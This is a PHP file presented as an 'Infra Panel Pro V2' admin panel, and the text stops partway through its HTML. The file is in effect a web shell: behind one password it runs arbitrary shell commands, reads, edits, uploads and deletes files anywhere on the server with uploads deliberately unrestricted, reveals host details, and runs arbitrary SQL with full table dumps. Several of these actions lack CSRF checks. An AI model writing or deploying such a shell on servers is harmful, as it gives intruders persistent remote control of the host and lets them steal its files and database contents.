<?php
session_start();

/****************** CONFIG ******************/
const AUTH_USER = 'Infra';
const AUTH_HASH = '$2a$10$3xRPyuUE5yl3XijUDhv88uYJAktHBJhfylFpRz5ez7eKfkUrQxJAi';
const MAX_EDIT_BYTES = 512*1024;
const MAX_UPLOAD_BYTES = 100*1024*1024; // 100MB Unrestricted uploads
$ALLOWED_EXT = []; // Empty array grants full, unrestricted access smoothly
/********************************************/

ini_set('display_errors',1);
ini_set('display_startup_errors',1);
error_reporting(E_ALL);

// ------------------- AUTH -------------------
$loginError = '';
if (!isset($_SESSION['authed']) || $_SESSION['authed']!==true) {
    if ($_SERVER['REQUEST_METHOD']==='POST' && isset($_POST['user'],$_POST['password'])) {
        $postUser = is_string($_POST['user']) ? $_POST['user'] : '';
        $postPass = is_string($_POST['password']) ? $_POST['password'] : '';
        if (hash_equals(AUTH_USER,$postUser) && password_verify($postPass, AUTH_HASH)) {
            $_SESSION['authed']=true;
            $_SESSION['csrf']=bin2hex(random_bytes(24));
            header('Location: '.$_SERVER['PHP_SELF']);
            exit;
        } else { $loginError='Invalid credentials'; }
    }
    echo '<!doctype html><meta charset="utf-8"><title>Login</title>
    <style>body{background:#0d0e12;color:#e2e8f0;font-family:system-ui,sans-serif;display:grid;place-items:center;height:100vh;margin:0}
    .card{background:#15171e;padding:25px;border-radius:10px;border:1px solid #262933;width:360px;box-sizing:border-box}
    input{width:100%;padding:10px;margin:8px 0;border-radius:6px;border:1px solid #262933;background:#0d0e12;color:#e2e8f0;box-sizing:border-box}
    button{padding:10px 14px;border-radius:8px;border:none;background:#3b82f6;color:#fff;cursor:pointer;width:100%;font-weight:bold}
    .err{color:#ef4444;margin-bottom:8px;text-align:center}</style>
    <div class="card"><h2>Panel Login</h2>';
    if ($loginError) echo '<div class="err">'.htmlspecialchars($loginError).'</div>';
    echo '<form method="post"><input name="user" placeholder="Username" value="' . htmlspecialchars(AUTH_USER) . '"><input name="password" type="password" placeholder="Password"><div style="height:8px"></div><button>Login</button></form></div>';
    exit;
}
if (isset($_POST['logout'])) { session_destroy(); header('Location: '.$_SERVER['PHP_SELF']); exit; }

// ------------------- HELPERS -------------------
function csrf_token(): string { return $_SESSION['csrf'] ?? ($_SESSION['csrf']=bin2hex(random_bytes(24))); }
function check_csrf($t): bool { return isset($_SESSION['csrf']) && hash_equals($_SESSION['csrf'], (string)$t); }
function joinPath($a,$b){return rtrim(str_replace('\\', '/', $a),'/').'/'.ltrim(str_replace('\\', '/', $b),'/');}
function normalizePath($p){
    $p = str_replace('\\', '/', $p);
    $r = @realpath($p);
    return $r === false ? $p : str_replace('\\', '/', $r);
}
function humanSize($b){$b=(int)$b;$u=['B','KB','MB','GB','TB'];$i=0;while($b>=1024&&$i<count($u)-1){$b/=1024;$i++;}return($i?number_format($b,2):$b).' '.$u[$i];}
function permString($path){$p=@fileperms($path);if($p===false)return'N/A';$t=($p&0x4000)?'d':'-';$m=[0x0100,0x0080,0x0040,0x0020,0x0010,0x0008,0x0004,0x0002,0x0001];$str='';foreach($m as $i=>$bit) $str.=($p&$bit)?'rwxrwxrwx'[$i]:'-';return $t.$str;}
function ownerGroup($path){if(function_exists('posix_getpwuid') && function_exists('posix_getgrgid')){$uid=@fileowner($path);$gid=@filegroup($path);$u=$uid!==false?(@posix_getpwuid($uid)['name']??$uid):'?';$g=$gid!==false?(@posix_getgrgid($gid)['name']??$gid):'?';return $u.':'.$g;} return 'N/A';}
function sanitizeFilename($name){$n=basename($name);$n=preg_replace('/[^\w\-. ]+/u','_',$n);if($n===''||$n==='.'||$n==='..')$n='file_'.bin2hex(random_bytes(4));return $n;}
function build_breadcrumbs($path){$path=str_replace('\\', '/', $path);$parts=explode('/',trim($path,'/'));$acc='';$out=[['label'=>'/','href'=>'?tab=files&p=/']];foreach($parts as $p){if($p==='') continue;$acc.='/'.$p;$out[]=['label'=>$p,'href'=>'?tab=files&p='.urlencode($acc)];}return $out;}

// ------------------- V2 COMPRESSION UTILS -------------------
function zip_compress($source, $destination) {
    if (!class_exists('ZipArchive')) return false;
    $zip = new ZipArchive(); if (!$zip->open($destination, ZipArchive::CREATE | ZipArchive::OVERWRITE)) return false;
    $source = str_replace('\\', '/', realpath($source));
    if (is_dir($source)) {
        $files = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($source), RecursiveIteratorIterator::LEAVE_SELF);
        foreach ($files as $file) {
            $file = str_replace('\\', '/', realpath($file));
            if (is_dir($file)) continue;
            $relativePath = substr($file, strlen($source) + 1);
            $zip->addFile($file, $relativePath);
        }
    } else if (is_file($source)) { $zip->addFile($source, basename($source)); }
    return $zip->close();
}
function zip_extract($archive, $destination) {
    if (!class_exists('ZipArchive')) return false;
    $zip = new ZipArchive(); if ($zip->open($archive) !== true) return false;
    $res = $zip->extractTo($destination); $zip->close(); return $res;
}

// ------------------- AJAX API ASYNCHRONOUS INTERCEPT ROUTER -------------------
if (!empty($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower($_SERVER['HTTP_X_REQUESTED_WITH']) == 'xmlhttprequest') {
    if (isset($_GET['api']) && $_GET['api'] === 'db_query' && isset($_SESSION['db_host'])) {
        header('Content-Type: application/json');
        try {
            $dsn = (isset($_SESSION['db_database']) && $_SESSION['db_database']) ? "mysql:host={$_SESSION['db_host']};dbname={$_SESSION['db_database']};charset=utf8mb4" : "mysql:host={$_SESSION['db_host']};charset=utf8mb4";
            $ajax_pdo = new PDO($dsn, $_SESSION['db_user'], $_SESSION['db_pass'] ?? '');
            $ajax_pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
            $q = $_POST['query'] ?? '';
            $stmt = $ajax_pdo->query($q);
            if (strtoupper(substr(trim($q), 0, 6)) === 'SELECT' || strtoupper(substr(trim($q), 0, 4)) === 'SHOW' || strtoupper(substr(trim($q), 0, 8)) === 'DESCRIBE') {
                echo json_encode(['success' => true, 'type' => 'select', 'data' => $stmt->fetchAll(PDO::FETCH_ASSOC)]);
            } else { echo json_encode(['success' => true, 'type' => 'modify', 'affected' => $stmt->rowCount()]); }
        } catch (Exception $e) { echo json_encode(['success' => false, 'error' => $e->getMessage()]); }
        exit;
    }
}

// ------------------- DATABASE FUNCTIONS -------------------
function test_db_connection($host, $user, $pass, $database = '') {
    try {
        $dsn = $database ? "mysql:host=$host;dbname=$database;charset=utf8mb4" : "mysql:host=$host;charset=utf8mb4";
        $pdo = new PDO($dsn, $user, $pass); $pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
        return ['success' => true, 'pdo' => $pdo];
    } catch (Exception $e) { return ['success' => false, 'error' => $e->getMessage()]; }
}
function get_databases($pdo) { try { return $pdo->query("SHOW DATABASES")->fetchAll(PDO::FETCH_COLUMN); } catch (Exception $e) { return []; } }
function get_tables($pdo, $database) { try { return $pdo->query("SHOW TABLES FROM `$database`")->fetchAll(PDO::FETCH_COLUMN); } catch (Exception $e) { return []; } }
function get_table_structure($pdo, $database, $table) { try { return $pdo->query("DESCRIBE `$database`.`$table`")->fetchAll(PDO::FETCH_ASSOC); } catch (Exception $e) { return []; } }
function get_table_data($pdo, $database, $table, $limit = 100, $offset = 0) { try { return $pdo->query("SELECT * FROM `$database`.`$table` LIMIT ".(int)$limit." OFFSET ".(int)$offset)->fetchAll(PDO::FETCH_ASSOC); } catch (Exception $e) { return []; } }
function get_total_rows($pdo, $database, $table) { try { return (int)$pdo->query("SELECT COUNT(*) as total FROM `$database`.`$table`")->fetch(PDO::FETCH_ASSOC)['total'] ?? 0; } catch (Exception $e) { return 0; } }

function execute_query($pdo, $query) {
    try {
        $stmt = $pdo->query($query); if ($stmt === false) return ['success' => false, 'error' => 'Query failed'];
        if (strtoupper(substr(trim($query), 0, 6)) === 'SELECT' || strtoupper(substr(trim($query), 0, 4)) === 'SHOW' || strtoupper(substr(trim($query), 0, 8)) === 'DESCRIBE') {
            return ['success' => true, 'data' => $stmt->fetchAll(PDO::FETCH_ASSOC), 'type' => 'select'];
        } else { return ['success' => true, 'affected' => $stmt->rowCount(), 'type' => 'modify']; }
    } catch (Exception $e) { return ['success' => false, 'error' => $e->getMessage()]; }
}
function update_table_row($pdo, $database, $table, $primary_key, $primary_value, $data) {
    try {
        $setParts = []; $params = [];
        foreach ($data as $column => $value) { $setParts[] = "`$column` = ?"; $params[] = $value; }
        $params[] = $primary_value;
        $stmt = $pdo->prepare("UPDATE `$database`.`$table` SET " . implode(', ', $setParts) . " WHERE `$primary_key` = ?");
        $stmt->execute($params); return ['success' => true, 'affected' => $stmt->rowCount()];
    } catch (Exception $e) { return ['success' => false, 'error' => $e->getMessage()]; }
}
function delete_table_row($pdo, $database, $table, $primary_key, $primary_value) {
    try {
        $stmt = $pdo->prepare("DELETE FROM `$database`.`$table` WHERE `$primary_key` = ?");
        $stmt->execute([$primary_value]); return ['success' => true, 'affected' => $stmt->rowCount()];
    } catch (Exception $e) { return ['success' => false, 'error' => $e->getMessage()]; }
}
function export_table_csv($pdo, $database, $table) {
    $data = $pdo->query("SELECT * FROM `$database`.`$table`")->fetchAll(PDO::FETCH_ASSOC); if (empty($data)) return '';
    $output = fopen('php://temp', 'r+'); fputcsv($output, array_keys($data[0]));
    foreach ($data as $row) { fputcsv($output, $row); } rewind($output);
    $csv = stream_get_contents($output); fclose($output); return $csv;
}
function export_table_json($pdo, $database, $table) { return json_encode($pdo->query("SELECT * FROM `$database`.`$table`")->fetchAll(PDO::FETCH_ASSOC), JSON_PRETTY_PRINT); }
function import_table_data($pdo, $database, $table, $data) {
    try {
        if (!is_array($data) || !$data || !is_array($data[0] ?? null)) return ['success' => false, 'error' => 'No importable rows'];
        $columns = array_keys($data[0]); $placeholders = '(' . implode(',', array_fill(0, count($columns), '?')) . ')';
        $stmt = $pdo->prepare("INSERT INTO `$database`.`$table` (`" . implode('`,`', $columns) . "`) VALUES " . $placeholders);
        $successCount = 0; foreach ($data as $row) { if ($stmt->execute(array_values($row))) $successCount++; }
        return ['success' => true, 'imported' => $successCount];
    } catch (Exception $e) { return ['success' => false, 'error' => $e->getMessage()]; }
}

// ------------------- STATE -------------------
$tab = $_GET['tab'] ?? 'info';
$rel = is_string($_GET['p'] ?? null) ? $_GET['p'] : __DIR__;
$current = normalizePath($rel ?: __DIR__);

// ------------------- DATABASE HANDLER -------------------
$db_output = ''; $db_databases = []; $db_tables = []; $db_structure = []; $db_data = [];
$db_connected = false; $current_database = $_GET['db_database'] ?? $_SESSION['db_database'] ?? '';
$current_table = $_GET['db_table'] ?? ''; $current_page = (int)($_GET['db_page'] ?? 1);
$per_page = 50; $total_rows = 0; $total_pages = 1; $pdo = null;

if (isset($_SESSION['db_host'], $_SESSION['db_user'])) {
    $result = test_db_connection($_SESSION['db_host'], $_SESSION['db_user'], $_SESSION['db_pass'] ?? '', $current_database);
    if ($result['success']) { $pdo = $result['pdo']; $db_connected = true; $db_databases = get_databases($pdo); }
    else { unset($_SESSION['db_host'], $_SESSION['db_user'], $_SESSION['db_pass'], $_SESSION['db_database']); }
}

if ($tab === 'database' && $_SERVER['REQUEST_METHOD'] === 'POST') {
    if (isset($_POST['db_connect'])) {
        $host = $_POST['db_host'] ?? 'localhost'; $user = $_POST['db_user'] ?? 'root'; $pass = $_POST['db_pass'] ?? '';
        $result = test_db_connection($host, $user, $pass);
        if ($result['success']) {
            $_SESSION['db_host'] = $host; $_SESSION['db_user'] = $user; $_SESSION['db_pass'] = $pass;
            $pdo = $result['pdo']; $db_output = "✅ Connected to MySQL server"; $db_connected = true; $db_databases = get_databases($pdo);
        } else { $db_output = "❌ Connection failed: " . $result['error']; }
    } elseif (isset($_POST['db_disconnect'])) {
        unset($_SESSION['db_host'], $_SESSION['db_user'], $_SESSION['db_pass'], $_SESSION['db_database']);
        $db_output = "Disconnected from database"; $db_connected = false; $pdo = null; $current_database = ''; $current_table = '';
    } elseif (isset($_POST['db_query']) && $db_connected) {
        $query = $_POST['db_query'] ?? '';
        if (!empty($query)) {
            $result = execute_query($pdo, $query);
            if ($result['success']) {
                if ($result['type'] === 'select') { $db_output = "✅ Query executed. Returned " . count($result['data']) . " rows."; $db_data = $result['data']; }
                else { $db_output = "✅ Query executed. Affected " . $result['affected'] . " rows."; }
            } else { $db_output = "❌ Query failed: " . $result['error']; }
        }
    } elseif (isset($_POST['update_row']) && $db_connected) {
        $database = $_POST['database'] ?? ''; $table = $_POST['table'] ?? ''; $primary_key = $_POST['primary_key'] ?? ''; $primary_value = $_POST['primary_value'] ?? ''; $data = $_POST['data'] ?? [];
        if ($database && $table && $primary_key && $primary_value) {
            $result = update_table_row($pdo, $database, $table, $primary_key, $primary_value, $data);
            $db_output = $result['success'] ? "✅ Row updated. Affected " . $result['affected'] . " rows." : "❌ Update failed: " . $result['error'];
        }
    } elseif (isset($_POST['delete_row']) && $db_connected) {
        $database = $_POST['database'] ?? ''; $table = $_POST['table'] ?? ''; $primary_key = $_POST['primary_key'] ?? ''; $primary_value = $_POST['primary_value'] ?? '';
        if ($database && $table && $primary_key && $primary_value) {
            $result = delete_table_row($pdo, $database, $table, $primary_key, $primary_value);
            $db_output = $result['success'] ? "✅ Row deleted. Affected " . $result['affected'] . " rows." : "❌ Delete failed: " . $result['error'];
        }
    } elseif (isset($_POST['import_data']) && $db_connected && isset($_FILES['import_file'])) {
        $database = $_POST['database'] ?? ''; $table = $_POST['table'] ?? ''; $file = $_FILES['import_file'];
        if ($database && $table && $file['error'] === UPLOAD_ERR_OK) {
            $content = file_get_contents($file['tmp_name']); $extension = strtolower(pathinfo($file['name'], PATHINFO_EXTENSION));
            if ($extension === 'csv') {
                $rows = array_map('str_getcsv', explode("\n", $content)); $headers = array_shift($rows); $data = [];
                foreach ($rows as $row) { if (count($row) === count($headers)) $data[] = array_combine($headers, $row); }
            } elseif ($extension === 'json') { $data = json_decode($content, true); }
            if (isset($data) && is_array($data)) {
                $result = import_table_data($pdo, $database, $table, $data);
                $db_output = $result['success'] ? "✅ Imported " . $result['imported'] . " rows successfully." : "❌ Import failed: " . $result['error'];
            }
        }
    }
}

if ($tab === 'database' && isset($_GET['export']) && $db_connected) {
    $database = $_GET['db_database'] ?? ''; $table = $_GET['db_table'] ?? ''; $format = $_GET['export'] ?? '';
    if ($database && $table) {
        if ($format === 'csv') {
            header('Content-Type: text/csv'); header('Content-Disposition: attachment; filename="' . $table . '.csv"');
            echo export_table_csv($pdo, $database, $table); exit;
        } elseif ($format === 'json') {
            header('Content-Type: application/json'); header('Content-Disposition: attachment; filename="' . $table . '.json"');
            echo export_table_json($pdo, $database, $table); exit;
        }
    }
}

if ($db_connected && $current_database) {
    $_SESSION['db_database'] = $current_database; $db_tables = get_tables($pdo, $current_database);
    if ($current_table) {
        $db_structure = get_table_structure($pdo, $current_database, $current_table);
        $total_rows = get_total_rows($pdo, $current_database, $current_table);
        $total_pages = max(1, ceil($total_rows / $per_page)); $offset = ($current_page - 1) * $per_page;
        $db_data = get_table_data($pdo, $current_database, $current_table, $per_page, $offset);
    }
}

// ------------------- DOWNLOAD HANDLER -------------------
if($tab==='files' && isset($_GET['dl']) && is_file($current) && is_readable($current)) {
    header('Content-Description: File Transfer'); header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="'.basename($current).'"'); header('Content-Transfer-Encoding: binary');
    header('Expires: 0'); header('Cache-Control: must-revalidate'); header('Pragma: public'); header('Content-Length: '.filesize($current));
    readfile($current); exit;
}

// ------------------- COMMAND EXECUTOR -------------------
$exec_output='';
if($tab==='exec' && isset($_POST['cmd'])){
    $cmd = is_string($_POST['cmd']) ? $_POST['cmd'] : '';
    $h = $cmd !== '' ? @popen($cmd,'r') : false;
    if($h){while(!feof($h)) $exec_output.=fgets($h); pclose($h);} elseif($cmd !== '') $exec_output="Unable to run command.";
}

// ------------------- FILES -------------------
$notice=''; $items=[];
if($tab==='files'){
    if($_SERVER['REQUEST_METHOD']==='POST' && isset($_POST['savefile'],$_POST['save_csrf']) && check_csrf($_POST['save_csrf'])){
        if(is_file($current) && is_writable($current)){
            if(strlen($_POST['savefile'])<=MAX_EDIT_BYTES){
                if(@file_put_contents($current,$_POST['savefile'])===false) $notice='Write failed.';
                else $notice='File saved successfully.';
            } else $notice='File too large.';
        } else $notice='File not writable or unreadable.';
    }

    if($_SERVER['REQUEST_METHOD']==='POST' && isset($_FILES['fileup'])){
        $f = $_FILES['fileup'];
        if ($f['error'] === UPLOAD_ERR_OK) {
            $ext = strtolower(pathinfo($f['name'], PATHINFO_EXTENSION));
            $e = ( (!empty($ALLOWED_EXT) && !in_array($ext, $ALLOWED_EXT)) ? "Forbidden extension context profile. " : '') . ($f['size'] > MAX_UPLOAD_BYTES ? "Too big. " : '');
            $dest = joinPath(is_dir($current) ? $current : dirname($current), sanitizeFilename($f['name']));
            if(!$e && move_uploaded_file($f['tmp_name'],$dest)) { @chmod($dest,0644); $notice = "Uploaded safely: <b>".htmlspecialchars($f['name'])."</b>"; } 
            else $notice = $e ?: "Upload failed.";
        }
    }

    if($_SERVER['REQUEST_METHOD']==='POST' && isset($_POST['action_csrf']) && check_csrf($_POST['action_csrf'])){
        $target = normalizePath($_POST['target'] ?? ''); $action = $_POST['action'] ?? '';
        $base_dir = is_dir($current) ? $current : dirname($current);
        if($target && strpos($target, rtrim(normalizePath($base_dir),'/').'/') === 0){
            switch($action){
                case 'delete':
                    if(is_file($target)){ @unlink($target); $notice="File deleted."; }
                    elseif(is_dir($target)){ @rmdir($target); $notice="Directory deleted (must be empty)."; }
                    break;
                case 'chmod':
                    if(preg_match('/^[0-7]{3,4}$/', $_POST['perm'] ?? '')){ @chmod($target, octdec($_POST['perm'])); $notice="Permissions changed."; }
                    break;
                case 'rename':
                    $newname = sanitizeFilename($_POST['newname'] ?? '');
                    if($newname && dirname($target) && @rename($target, joinPath(dirname($target),$newname))) $notice="Renamed to $newname";
                    break;
                case 'mkdir':
                    $newname = sanitizeFilename($_POST['newname'] ?? '');
                    if($newname && @mkdir(joinPath($base_dir,$newname), 0755)) $notice="Directory created: $newname";
                    break;
                case 'zip':
                    $zipName = basename($target) . '_' . date('Ymd_His') . '.zip'; $destZip = joinPath($base_dir, $zipName);
                    if(zip_compress($target, $destZip)) { $notice = "Archive compressed safely: <b>$zipName</b>"; }
                    else { $notice = "Compression operation anomaly."; }
                    break;
                case 'unzip':
                    if(zip_extract($target, $base_dir)) { $notice = "Archive extracted inside working repository container."; }
                    else { $notice = "Extraction operation anomaly."; }
                    break;
            }
        }
    }

    $filter = $_GET['filter'] ?? '';
    $dir_to_scan = is_dir($current) ? $current : dirname($current);
    if(is_dir($dir_to_scan)){
        $dh=@opendir($dir_to_scan);
        if($dh){
            while(($f=readdir($dh))!==false){
                if($f==='.' || $f==='..') continue;
                $full=joinPath($dir_to_scan,$f);
                $items[]=[
                    'name'=>$f, 'isDir'=>is_dir($full), 'size'=>is_dir($full)?0:@filesize($full),
                    'mtime'=>@filemtime($full), 'perm'=>permString($full), 'own'=>ownerGroup($full), 'rel'=>$full
                ];
            } closedir($dh);
        }
        if($filter!==''){ $items = array_filter($items, function($it) use($filter){ return stripos($it['name'], $filter)!==false; }); }
        usort($items,function($a,$b){ if($a['isDir']!==$b['isDir']) return $a['isDir']?-1:1; return strnatcasecmp($a['name'],$b['name']); });
    }
}

function isTextLike($path){
    if(!is_file($path) || !is_readable($path)) return false;
    $bin = ['jpg','jpeg','png','gif','webp','bmp','ico','pdf','zip','gz','tar','bz2','7z','rar','mp3','mp4','avi','mov','mkv','woff','woff2','ttf','otf','exe','so','dll','bin','db','sqlite'];
    if(in_array(strtolower(pathinfo($path, PATHINFO_EXTENSION)), $bin, true)) return false;
    $h = @fopen($path,'rb'); if(!$h) return false;
    $chunk = (string)fread($h, 4096); fclose($h);
    return $chunk === '' || (strpos($chunk, "\0") === false && preg_match('//u', $chunk) === 1);
}

$viewFile=false; $editFile=false; $fileContent='';
if($tab==='files' && file_exists($current)) {
    if(is_file($current)) {
        if(isset($_GET['view']) || isset($_GET['edit'])) {
            $viewFile = isset($_GET['view']); $editFile = isset($_GET['edit']);
            $fileContent=@file_get_contents($current);
        }
    }
}
?><!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Infra Panel Pro V2</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
:root{--accent:#3b82f6;--text:#e2e8f0;--text-muted:#64748b;--danger:#ef4444;--success:#22c55e}
body{margin:0;background:#0d0e12;color:#e2e8f0;font:14px/1.4 system-ui,sans-serif;box-sizing:border-box}
*,*:before,*:after{box-sizing:inherit}
.nav{display:flex;gap:8px;padding:12px;background:#15171e;border-bottom:1px solid #262933;align-items:center;flex-wrap:wrap}
.nav a{color:#94a3b8;text-decoration:none;padding:8px 12px;border-radius:6px;border:1px solid transparent}
.nav a.active{background:#3b82f6;color:#fff;border-color:#3b82f6}
.nav a:hover{background:#262933;color:#e2e8f0}
.container{max-width:1400px;margin:18px auto;padding:16px}
.card{background:#15171e;padding:20px;border-radius:8px;border:1px solid #262933;margin-bottom:20px;box-shadow:0 1px 3px rgba(0,0,0,0.3)}
.btn{padding:8px 16px;border-radius:6px;background:#3b82f6;border:none;color:#fff;cursor:pointer;font-size:14px;text-decoration:none;display:inline-block;font-weight:600}
.btn:hover{background:#2563eb}
.btn-danger{background:#ef4444}
.btn-danger:hover{background:#dc2626}
.btn-success{background:#22c55e}
.btn-success:hover{background:#16a34a}
.btn-warning{background:#eab308;color:#0f172a}
.btn-warning:hover{background:#ca8a04}
.table{width:100%;border-collapse:collapse;margin-top:12px;background:#15171e}
.table th,.table td{padding:12px;border-bottom:1px solid #262933;text-align:left}
.table th{background:#0d0e12;font-weight:600;color:#94a3b8}
.table tr:hover{background:#1c1f26}
.small{color:#64748b;font-size:13px}
.notice{padding:12px;background:rgba(34,197,94,0.15);border:1px solid #22c55e;border-radius:6px;margin-bottom:16px;color:#4ade80}
.notice.error{background:rgba(239,68,68,0.15);border-color:#ef4444;color:#f87171}
.pre{background:#0d0e12;padding:16px;border-radius:6px;overflow:auto;border:1px solid #262933;color:#3dd68c;max-height:600px;font-family:monospace;white-space:pre-wrap}
.breadcrumb{display:flex;gap:6px;align-items:center;flex-wrap:wrap;margin-bottom:16px}
.breadcrumb a{color:#3b82f6;text-decoration:none;padding:6px 10px;background:#15171e;border-radius:6px;border:1px solid #262933}
.breadcrumb a:hover{background:#262933}
textarea{width:100%;background:#0d0e12;color:#e2e8f0;padding:12px;border-radius:6px;border:1px solid #262933;font-family:monospace;font-size:13px;min-height:200px;box-sizing:border-box}
input[type=text],input[type=password],input[type=file],select{width:100%;padding:10px;border-radius:6px;border:1px solid #262933;background:#0d0e12;color:#e2e8f0;font-size:14px;box-sizing:border-box}
.form-group{margin-bottom:16px}
.form-label{display:block;margin-bottom:8px;font-weight:500;color:#94a3b8}
.db-tables{display:grid;grid-template-columns:repeat(auto-fill, minmax(200px, 1fr));gap:10px;margin:16px 0}
.db-table-item{padding:12px;background:#0d0e12;border:1px solid #262933;border-radius:6px;text-align:center}
.db-table-item:hover{background:#1c1f26;border-color:#3b82f6}
.db-table-item a{color:#e2e8f0;text-decoration:none;display:block}
.file-actions{margin:16px 0;padding:16px;background:#0d0e12;border-radius:6px;border:1px solid #262933}
.action-buttons{display:flex;gap:10px;flex-wrap:wrap;margin-top:10px;align-items:center}
.inline-form{display:inline-block;margin:0}
.editable-row{cursor:pointer}
.editable-row:hover{background:rgba(59,130,246,0.1)!important}
.modal{display:none;position:fixed;z-index:1000;left:0;top:0;width:100%;height:100%;background-color:rgba(0,0,0,0.6)}
.modal-content{background-color:#15171e;margin:5% auto;padding:20px;border-radius:8px;width:80%;max-width:600px;border:1px solid #262933}
.modal-header{display:flex;justify-content:space-between;align-items:center;margin-bottom:16px;border-bottom:1px solid #262933;padding-bottom:10px}
.modal-close{background:none;border:none;font-size:24px;cursor:pointer;color:#64748b}
.db-table-item.active{background:#3b82f6;border-color:#3b82f6}
.db-table-item.active a{color:#fff}
#ace_editor_instance{width:100%;min-height:450px;border-radius:6px;border:1px solid #262933;margin-bottom:15px;}
</style>
<script src="https://cdnjs.cloudflare.com/ajax/libs/ace/1.43.3/ace.js"></script>
</head>
<body>
<div class="nav">
  <a href="?tab=info" class="<?= $tab==='info'?'active':'' ?>">General Information</a>
  <a href="?tab=exec" class="<?= $tab==='exec'?'active':'' ?>">Command Executor</a>
  <a href="?tab=files&p=<?= urlencode(is_dir($current) ? $current : dirname($current)) ?>" class="<?= $tab==='files'?'active':'' ?>">File Manager</a>
  <a href="?tab=database" class="<?= $tab==='database'?'active':'' ?>">Database Manager</a>
  <form method="post" style="margin-left:auto"><input type="hidden" name="logout" value="1"><button class="btn btn-danger">Logout</button></form>
</div>
<div class="container">

<?php if($tab==='info'): ?>
  <div class="card"><h2>General Information Matrix</h2>
  <ul style="line-height:2; list-style-type:square;">
    <li><strong>OS:</strong> <?=htmlspecialchars(php_uname())?></li>
    <li><strong>PHP Version:</strong> <?=htmlspecialchars(phpversion())?></li>
    <li><strong>User:</strong> <?=htmlspecialchars(get_current_user().' UID:'.getmyuid().' GID:'.getmygid())?></li>
    <li><strong>Server Software:</strong> <?=htmlspecialchars($_SERVER['SERVER_SOFTWARE']??'N/A')?></li>
    <li><strong>Server IP:</strong> <?=htmlspecialchars($_SERVER['SERVER_ADDR']??gethostbyname(gethostname()))?></li>
    <li><strong>Your IP:</strong> <?=htmlspecialchars($_SERVER['REMOTE_ADDR']??'N/A')?></li>
  </ul></div>

<?php elseif($tab==='exec'): ?>
  <div class="card">
    <h2>Command Executor Shell Console</h2>
    <form method="post"><input name="cmd" placeholder="ls -la /etc" style="width:75%; display:inline-block"><button class="btn" style="margin-left:8px">Run Command Pipeline</button></form>
    <?php if($exec_output!==''): ?><h3>Output Log</h3><pre class="pre"><?=htmlspecialchars($exec_output)?></pre><?php endif; ?>
  </div>

<?php elseif($tab==='database'): ?>
  <div class="card">
    <h2>Relational Database Manager Dashboard</h2>
    
    <div id="statusNoticeWrapper"><?php if($db_output): ?><div class="notice <?= strpos($db_output, '❌') !== false ? 'error' : '' ?>"><?=htmlspecialchars($db_output)?></div><?php endif; ?></div>

    <?php if(!$db_connected): ?>
      <form method="post">
        <div class="form-group"><label class="form-label">Database Host</label><input type="text" name="db_host" value="<?=htmlspecialchars($_SESSION['db_host'] ?? 'localhost')?>" required></div>
        <div class="form-group"><label class="form-label">Database User</label><input type="text" name="db_user" value="<?=htmlspecialchars($_SESSION['db_user'] ?? 'root')?>" required></div>
        <div class="form-group"><label class="form-label">Database Password</label><input type="password" name="db_pass" value="" placeholder="Password"></div>
        <button type="submit" name="db_connect" class="btn btn-success">Connect to MySQL Server</button>
      </form>
    <?php else: ?>
      <div class="notice" style="background:rgba(59,130,246,0.1); border-color:#3b82f6; color:#e2e8f0;">
        ✅ Linked server context: <strong><?=htmlspecialchars($_SESSION['db_host'] ?? '')?></strong> as <strong><?=htmlspecialchars($_SESSION['db_user'] ?? '')?></strong>
        <form method="post" class="inline-form" style="margin-left:20px"><button type="submit" name="db_disconnect" class="btn btn-danger">Disconnect</button></form>
      </div>

      <h3>Select Active Schema</h3>
      <div class="db-tables">
        <?php foreach($db_databases as $db): ?>
          <div class="db-table-item <?= $current_database === $db ? 'active' : '' ?>"><a href="?tab=database&db_database=<?=urlencode($db)?>"><?=htmlspecialchars($db)?></a></div>
        <?php endforeach; ?>
      </div>

      <?php if($current_database): ?>
        <h3>Database: <?=htmlspecialchars($current_database)?> — Table Entities</h3>
        <div class="db-tables">
          <?php foreach($db_tables as $table): ?>
            <div class="db-table-item <?= $current_table === $table ? 'active' : '' ?>"><a href="?tab=database&db_database=<?=urlencode($current_database)?>&db_table=<?=urlencode($table)?>"><?=htmlspecialchars($table)?></a></div>
          <?php endforeach; ?>
        </div>
      <?php endif; ?>

      <?php if($current_table): ?>
        <?php
        $primary_key = ''; foreach ($db_structure as $column) { if ($column['Key'] === 'PRI') { $primary_key = $column['Field']; break; } }
        if (!$primary_key && count($db_structure) > 0) { $primary_key = $db_structure[0]['Field']; }
        ?>
        <h3>Target Matrix: <?=htmlspecialchars($current_table)?></h3>
        <div class="action-buttons" style="margin-bottom: 20px;">
          <a href="?tab=database&db_database=<?=urlencode($current_database)?>&db_table=<?=urlencode($current_table)?>&export=csv" class="btn btn-success">Export CSV</a>
          <a href="?tab=database&db_database=<?=urlencode($current_database)?>&db_table=<?=urlencode($current_table)?>&export=json" class="btn btn-success">Export JSON</a>
        </div>
        
        <h4>Attributes Field Structure</h4>
        <table class="table">
          <thead><tr><th>Field</th><th>Type</th><th>Null</th><th>Key</th><th>Default</th><th>Extra</th></tr></thead>
          <tbody>
          <?php foreach($db_structure as $column): ?>
            <tr>
              <td><strong><?=htmlspecialchars($column['Field'])?></strong></td>
              <td><?=htmlspecialchars($column['Type'])?></td>
              <td><?=htmlspecialchars($column['Null'])?></td>
              <td><?=htmlspecialchars($column['Key'])?></td>
              <td><?=htmlspecialchars($column['Default'] ?? 'NULL')?></td>
              <td><?=htmlspecialchars($column['Extra'])?></td>
            </tr>
          <?php endforeach; ?>
          </tbody>
        </table>

        <h4>Records Array Grid (<?=$total_rows?> matching rows)</h4>
        <?php if($total_pages > 1): ?>
        <div class="pagination" style="margin: 10px 0;">
          Pages: <?php for($i = 1; $i <= $total_pages; $i++): ?>
            <a href="?tab=database&db_database=<?=urlencode($current_database)?>&db_table=<?=urlencode($current_table)?>&db_page=<?=$i?>" class="btn <?= $current_page == $i ? 'active' : '' ?>" style="padding: 4px 8px; margin: 0 2px; font-size:12px"><?=$i?></a>
          <?php endfor; ?>
        </div>
        <?php endif; ?>

        <?php if(!empty($db_data)): ?>
          <div style="overflow-x:auto">
